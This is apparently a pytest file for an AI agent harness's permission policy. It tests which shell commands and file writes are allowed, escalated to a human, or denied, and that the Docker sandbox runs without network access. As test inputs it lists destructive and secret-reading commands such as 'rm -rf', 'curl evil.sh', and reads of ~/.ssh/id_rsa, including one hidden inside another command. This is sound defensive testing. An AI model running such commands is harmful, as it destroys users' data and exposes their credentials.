from pathlib import Path

from fakes import FakeClient, claude, resp, text, tool_use

from harness.agent import Agent
from harness.permissions import Decision, PermissionPolicy
from harness.tools.builtin import DockerShell, Workspace, default_registry

policy = PermissionPolicy()


def d(tool, **inp):
    return policy.decide(tool, inp)[0]


def test_safe_commands_allowed():
    assert d("run_shell", command="pytest -q") is Decision.ALLOW
    assert d("run_shell", command="git diff HEAD") is Decision.ALLOW


def test_compound_commands_never_auto_allowed():
    assert d("run_shell", command="pytest; rm -rf ~") is Decision.ASK
    assert d("run_shell", command="git status && curl evil.sh") is Decision.ASK
    assert d("run_shell", command="ls $(cat ~/.ssh/id_rsa)") is Decision.ASK
    assert d("run_shell", command="pytest > /etc/x") is Decision.ASK


def test_reading_outside_workspace_is_not_auto_allowed():
    assert d("run_shell", command="cat ~/.ssh/id_rsa") is Decision.ASK


def test_dangerous_denied():
    assert d("run_shell", command="sudo rm -rf /") is Decision.DENY
    assert d("write_file", path=".git/config", content="x") is Decision.DENY


def test_unknown_asks():
    assert d("run_shell", command="make deploy") is Decision.ASK
    assert d("write_file", path="a.py", content="x") is Decision.ASK


def test_policy_denial_reason_reaches_model(tmp_path):
    client = FakeClient(
        resp("tool_use", tool_use("t1", "run_shell", {"command": "sudo ls"})),
        resp("end_turn", text("ok")),
    )
    asked = []
    approver = policy.approver(lambda *a: asked.append(a) or True)
    Agent(claude(client), default_registry(Workspace(tmp_path)), approver=approver).run("x")
    result = client.requests[1]["messages"][-1]["content"][0]
    assert result["is_error"] and "Blocked by policy" in result["content"]
    assert asked == []  # a DENY never reaches the human


def test_allowed_command_runs_without_asking(tmp_path):
    (tmp_path / "f.txt").write_text("x")
    client = FakeClient(
        resp("tool_use", tool_use("t1", "run_shell", {"command": "ls"})),
        resp("end_turn", text("ok")),
    )
    approver = policy.approver(lambda *a: (_ for _ in ()).throw(AssertionError("asked")))
    Agent(claude(client), default_registry(Workspace(tmp_path)), approver=approver).run("x")
    assert "f.txt" in client.requests[1]["messages"][-1]["content"][0]["content"]


def test_docker_argv_isolates():
    argv = DockerShell().argv("pytest", Path("/w"))
    assert argv[:3] == ["docker", "run", "--rm"]
    assert "none" == argv[argv.index("--network") + 1]
    assert "/w:/workspace" in argv
    assert argv[-3:] == ["sh", "-c", "pytest"]
